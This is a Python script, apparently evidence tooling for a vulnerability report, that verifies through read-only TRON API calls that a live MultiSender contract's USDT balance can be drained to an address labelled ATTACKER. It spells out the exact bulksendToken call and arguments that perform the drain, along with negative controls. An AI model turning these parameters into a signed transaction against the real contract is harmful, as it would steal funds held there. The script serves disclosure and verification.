#!/usr/bin/env python3
"""EX-416 TRONSAVE MultiSender — read-only fresh live-state verification.

No signing, no broadcasting, no state-changing calls. Uses only public keyless
TRON HTTP APIs:
  - https://tron-rpc.publicnode.com (Tron node REST + JSON-RPC)
  - https://api.trongrid.io (JSON-RPC eth_getCode fallback)
  - https://apilist.tronscanapi.com (token overview)
  - https://api.tronsave.io (energy rental quote)
  - https://coins.llama.fi (price)
Run from the EX folder:
  python3 evidence/live_checks.py
Writes raw JSON under evidence/.
"""
import hashlib
import json
import os
import time
import urllib.error
import urllib.request

from eth_abi import encode

BASE = "https://tron-rpc.publicnode.com"
TRONGRID = "https://api.trongrid.io"
OUT = os.path.dirname(os.path.abspath(__file__))

B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
B58D = {c: i for i, c in enumerate(B58)}

MS = "TVy3BzRk9o5J1oTNewbdz4ne9ZCeBsopJC"
USDT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"
ATTACKER = "T9yD14Nj9j7xAB4dbGeiX9h8upPPuQyPkv"
DEPLOYER = "TQho1NdotF85oRUjTSyQrgZMGvzMQpMpT1"
UNIQUE_ID = bytes.fromhex("5a" * 32)
USDT_TOPIC = "ddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef"

CONTRACTS = {
    "TFsHUjAHKPPpQzhr5PD2iRUSxtj4vHPenM": "TronSave",
    "THKmzyFfbYts3rzT6GfGEb946QCHueEnHi": "RelayHubToken",
    "TYLUEy2NgRkfy1frc8W26UmYe1iCqufLov": "ResourceQuery",
    "TEbcqok9uuL7s7A2g58nPVsk2QF671GQGn": "Migrations",
    "TNMdt2ZJhhbFPhuAc41VHLrWJdimtEkQ2R": "RelayHubWTRX",
    "TXNWKnsjrjkBpmUERQiVHMagcM3rf1PZ39": "ResourceQuery",
    "TYyazPen5NXWAXudphjTdVcPxtgFiiYjrq": "Migrations",
    "TVy3BzRk9o5J1oTNewbdz4ne9ZCeBsopJC": "MultiSender",
    "TTGS6SApX1oF3HsWviPciLgL8ByB9TY6ko": "ExampleDapp",
    "TXEteJGk9AKwYavo11d53Z6CWWb7rAAgMc": "ExampleDapp2",
    "TSbK9BH4j124LuGzRbnJ6JyehV6qiypG6L": "Forwarder",
    "TGVxuBhZzPGwiZ7SP8D36GM3qR4FFTHyw7": "BatchQuery",
}


def b58dec(s):
    n = 0
    for c in s:
        n = n * 58 + B58D[c]
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    pad = len(s) - len(s.lstrip("1"))
    return b"\x00" * pad + b


def t20(s):
    return "0x" + b58dec(s)[:-4].hex()[2:]


def b58check(hex40_with_version):
    alphabet = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
    raw = bytes.fromhex(hex40_with_version)
    chk = hashlib.sha256(hashlib.sha256(raw).digest()).digest()[:4]
    b = raw + chk
    n = int.from_bytes(b, "big")
    out = ""
    while n:
        n, r = divmod(n, 58)
        out = alphabet[r] + out
    for byte in b:
        if byte == 0:
            out = "1" + out
        else:
            break
    return out


def post(path, body, base=BASE, retries=5):
    last = None
    for i in range(retries):
        try:
            req = urllib.request.Request(
                base + path,
                data=json.dumps(body).encode(),
                headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
            )
            return json.load(urllib.request.urlopen(req, timeout=40))
        except Exception as e:
            last = str(e)
            time.sleep(2 + i * 2)
    return {"err": last}


def get(url, retries=5):
    last = None
    for i in range(retries):
        try:
            req = urllib.request.Request(
                url, headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json"}
            )
            return json.load(urllib.request.urlopen(req, timeout=40))
        except Exception as e:
            last = str(e)
            time.sleep(2 + i * 2)
    return {"err": last}


def save(name, obj):
    with open(os.path.join(OUT, name), "w") as f:
        json.dump(obj, f, indent=1)
    print("wrote", name)


def usdt_balance(owner):
    arg = encode(["address"], [t20(owner)]).hex()
    r = post(
        "/wallet/triggerconstantcontract",
        {
            "owner_address": ATTACKER,
            "contract_address": USDT,
            "function_selector": "balanceOf(address)",
            "parameter": arg,
            "visible": True,
        },
    )
    raw = int(r.get("constant_result", ["0"])[0], 16) if r.get("constant_result") else None
    return raw, r


def decode_usdt_logs(logs):
    out = []
    usdt_hex = t20(USDT)[2:].lower()
    seen_usdt = False
    for lg in logs or []:
        if lg.get("address", "").lower() == usdt_hex:
            seen_usdt = True
    for lg in logs or []:
        topics = lg.get("topics") or []
        if topics and topics[0].lower() == USDT_TOPIC and len(topics) >= 3:
            out.append(
                {
                    "address": lg.get("address"),
                    "from": topics[1][-40:],
                    "to": topics[2][-40:],
                    "amount_raw": int(lg.get("data", "0") or "0", 16),
                }
            )
    return {"usdt_log_detected": seen_usdt, "transfers": out}


def simulate(selector, args_types, args_values, owner=ATTACKER, call_value=0):
    args = encode(args_types, args_values)
    return post(
        "/wallet/triggerconstantcontract",
        {
            "owner_address": owner,
            "contract_address": MS,
            "function_selector": selector,
            "parameter": args.hex(),
            "visible": True,
            "call_value": call_value,
        },
    )


def main():
    # 1. fresh block pin
    block = post("/wallet/getnowblock", {})
    bh = block.get("block_header", {})
    raw = bh.get("raw_data", {})
    pin = {
        "source": BASE + "/wallet/getnowblock",
        "block_number": raw.get("number"),
        "block_timestamp_ms": raw.get("timestamp"),
        "block_id": block.get("blockID"),
        "block_header": bh,
    }
    save("pin_block_raw.json", pin)
    block_num = raw.get("number")
    block_ts = raw.get("timestamp")

    # 2. live MultiSender code
    req = urllib.request.Request(
        TRONGRID + "/jsonrpc",
        data=json.dumps(
            {
                "jsonrpc": "2.0",
                "id": 1,
                "method": "eth_getCode",
                "params": [t20(MS), "latest"],
            }
        ).encode(),
        headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
    )
    code_resp = json.load(urllib.request.urlopen(req, timeout=40))
    code_hex = code_resp.get("result", "")
    code_bytes = bytes.fromhex(code_hex[2:])
    code_info = {
        "address": MS,
        "hex_address": t20(MS),
        "rpc_call": f"eth_getCode({t20(MS)}, latest) @ {TRONGRID}/jsonrpc",
        "code_len_bytes": len(code_bytes),
        "code_sha256": hashlib.sha256(code_bytes).hexdigest(),
        "code_hex_sha256": hashlib.sha256(code_hex.encode()).hexdigest(),
        "raw_rpc_response": code_resp,
        "note": "TronGrid/JSON-RPC supports tag latest only; non-proxy contract created block 54050963, no upgrade path.",
        "runtime_bytes_snapshot_dossier": 3481,
        "sha256_snapshot_dossier": "2c118dab906b4afc65f696c230a7dcfc5f8abd22bfdd7cdc952b568ecba6e7cd",
    }
    save("code_hash_fresh.json", code_info)

    # 3. account state
    ms_acct = post("/wallet/getaccount", {"address": MS, "visible": True})
    atk_acct = post("/wallet/getaccount", {"address": ATTACKER, "visible": True})
    save("accounts_fresh.json", {"MultiSender": ms_acct, "attacker": atk_acct})

    # 4. USDT balances
    ms_usdt, ms_usdt_raw = usdt_balance(MS)
    atk_usdt, atk_usdt_raw = usdt_balance(ATTACKER)
    save(
        "usdt_balances_fresh.json",
        {
            "usdt": USDT,
            "hex_address": t20(USDT),
            "MultiSender_balance_raw": ms_usdt,
            "MultiSender_balance_ui": (ms_usdt or 0) / 1e6,
            "attacker_balance_raw": atk_usdt,
            "raw_calls": {"ms": ms_usdt_raw, "attacker": atk_usdt_raw},
        },
    )

    # 5. Tronscan token overview (paced)
    overview = get(
        "https://apilist.tronscanapi.com/api/account/token_asset_overview?address=" + MS
    )
    save("tronscan_token_overview.json", overview)

    # 6. TRC10 assets held by MultiSender
    trc10 = {}
    for row in ms_acct.get("assetV2", []):
        tid = row["key"]
        raw_amount = row["value"]
        detail = post("/wallet/getassetissuebyid", {"value": tid})
        trc10[tid] = {
            "balance_raw": raw_amount,
            "asset_detail": detail,
            "name_hex": detail.get("name"),
            "abbr_hex": detail.get("abbr"),
            "precision": detail.get("precision"),
            "balance_ui": raw_amount / (10 ** int(detail.get("precision", 0)))
            if detail.get("precision") is not None
            else None,
        }
    save("multisender_trc10_balances.json", trc10)

    # 7. fresh exploit simulation
    ms_bal = ms_usdt or 0
    sim = simulate(
        "bulksendToken(address,address[],uint256[],bytes32)",
        ["address", "address[]", "uint256[]", "bytes32"],
        [t20(USDT), [t20(ATTACKER), t20(ATTACKER)], [0, ms_bal], UNIQUE_ID],
    )
    save("poc_simulation_fresh_raw.json", sim)
    sim_summary = {
        "pinned_block": block_num,
        "block_timestamp_ms": block_ts,
        "owner_address": ATTACKER,
        "contract_address": MS,
        "selector": "bulksendToken(address,address[],uint256[],bytes32)",
        "args": [USDT, [ATTACKER, ATTACKER], [0, ms_bal], "0x" + UNIQUE_ID.hex()],
        "result": sim.get("result"),
        "energy_used": sim.get("energy_used"),
        "energy_penalty": sim.get("energy_penalty"),
        "constant_result": sim.get("constant_result"),
        "transaction_txID": sim.get("transaction", {}).get("txID"),
        "transaction_raw_data_hex_bytes": len(
            sim.get("transaction", {}).get("raw_data_hex", "")
        )
        // 2,
        "logs": sim.get("logs"),
        "decoded_usdt_logs": decode_usdt_logs(sim.get("logs")),
        "drain_transfer_detected": any(
            t["from"] == t20(MS)[2:].lower()
            and t["to"] == t20(ATTACKER)[2:].lower()
            and t["amount_raw"] == ms_bal
            for t in decode_usdt_logs(sim.get("logs"))["transfers"]
        ),
    }
    save("poc_simulation_fresh.json", sim_summary)

    # 8. negative controls
    controls = {}
    variants = {
        "simple_transfer_3000000": (
            "bulksendTokenSimple(address,address[],uint256[],bytes32)",
            ["address", "address[]", "uint256[]", "bytes32"],
            [t20(USDT), [t20(ATTACKER)], [3_000_000], bytes.fromhex("5b" * 32)],
        ),
        "send_3000000_from_caller": (
            "bulksendToken(address,address[],uint256[],bytes32)",
            ["address", "address[]", "uint256[]", "bytes32"],
            [t20(USDT), [t20(ATTACKER), t20(ATTACKER)], [3_000_000, 3_000_000], bytes.fromhex("5c" * 32)],
        ),
        "send_1_from_caller": (
            "bulksendToken(address,address[],uint256[],bytes32)",
            ["address", "address[]", "uint256[]", "bytes32"],
            [t20(USDT), [t20(ATTACKER), t20(ATTACKER)], [1, 1_000_000], bytes.fromhex("5d" * 32)],
        ),
        "over_balance_3000001": (
            "bulksendToken(address,address[],uint256[],bytes32)",
            ["address", "address[]", "uint256[]", "bytes32"],
            [t20(USDT), [t20(ATTACKER), t20(ATTACKER)], [0, 3_000_001], bytes.fromhex("5e" * 32)],
        ),
        "zero_zero": (
            "bulksendToken(address,address[],uint256[],bytes32)",
            ["address", "address[]", "uint256[]", "bytes32"],
            [t20(USDT), [t20(ATTACKER), t20(ATTACKER)], [0, 0], bytes.fromhex("5f" * 32)],
        ),
        "drain_small_1": (
            "bulksendToken(address,address[],uint256[],bytes32)",
            ["address", "address[]", "uint256[]", "bytes32"],
            [t20(USDT), [t20(ATTACKER), t20(ATTACKER)], [0, 1], bytes.fromhex("60" * 32)],
        ),
    }
    for name, (selector, types, vals) in variants.items():
        r = simulate(selector, types, vals)
        def ser(x):
            if isinstance(x, (bytes, bytearray)):
                return "0x" + bytes(x).hex()
            if isinstance(x, list):
                return [ser(y) for y in x]
            return x
        controls[name] = {
            "selector": selector,
            "args": ser(vals),
            "result": r.get("result"),
            "energy_used": r.get("energy_used"),
            "constant_result": r.get("constant_result"),
            "logs": r.get("logs"),
            "decoded_usdt_logs": decode_usdt_logs(r.get("logs")),
        }
    # replay guard: checkTxExist returns false for fresh id under attacker
    chk = post(
        "/wallet/triggerconstantcontract",
        {
            "owner_address": ATTACKER,
            "contract_address": MS,
            "function_selector": "checkTxExist(bytes32)",
            "parameter": UNIQUE_ID.hex(),
            "visible": True,
        },
    )
    controls["checkTxExist_fresh_uid"] = {
        "result": chk.get("result"),
        "constant_result": chk.get("constant_result"),
    }
    save("negative_controls_fresh.json", controls)

    # 9. chain params
    params = post("/wallet/getchainparameters", {})
    save("chain_parameters_fresh.json", params)

    # 10. prices
    prices = get("https://coins.llama.fi/prices/current/coingecko:tron,coingecko:tether")
    save("prices_fresh.json", prices)

    # 11. TronSave live energy quote
    try:
        req = urllib.request.Request(
            "https://api.tronsave.io/v2/estimate-buy-resource",
            data=json.dumps(
                {
                    "resourceAmount": sim.get("energy_used"),
                    "durationSec": 900,
                    "resourceType": "ENERGY",
                    "unitPrice": "SLOW",
                }
            ).encode(),
            headers={
                "Content-Type": "application/json",
                "User-Agent": "Mozilla/5.0",
                "Origin": "https://tronsave.io",
                "Referer": "https://tronsave.io/",
            },
        )
        tronsave = json.load(urllib.request.urlopen(req, timeout=30))
    except Exception as e:
        tronsave = {"err": str(e)}
    save("tronsave_energy_quote_fresh.json", tronsave)

    # 12. all deployer contracts: native balance, USDT balance, token overview
    balances = {}
    for addr, name in CONTRACTS.items():
        acct = post("/wallet/getaccount", {"address": addr, "visible": True})
        bal, raw_bal = usdt_balance(addr)
        balances[addr] = {
            "name": name,
            "native_sun": acct.get("balance", 0),
            "assetV2": acct.get("assetV2", []),
            "usdt_balance_raw": bal,
            "usdt_balance_ui": (bal or 0) / 1e6,
            "raw_usdt_call": raw_bal,
        }
    save("all_deployer_contract_balances_fresh.json", balances)

    # 13. metadata
    save(
        "live_checks_meta.json",
        {
            "script": "evidence/live_checks.py",
            "endpoints": [BASE, TRONGRID, "https://apilist.tronscanapi.com", "https://coins.llama.fi"],
            "block_number": block_num,
            "block_timestamp_ms": block_ts,
            "block_id": block.get("blockID"),
            "state_checked_at_unix": time.time(),
            "read_only": True,
            "note": "All reads are eth_call/constant-call/HTTP GET; no signed or broadcast transaction.",
        },
    )


if __name__ == "__main__":
    main()
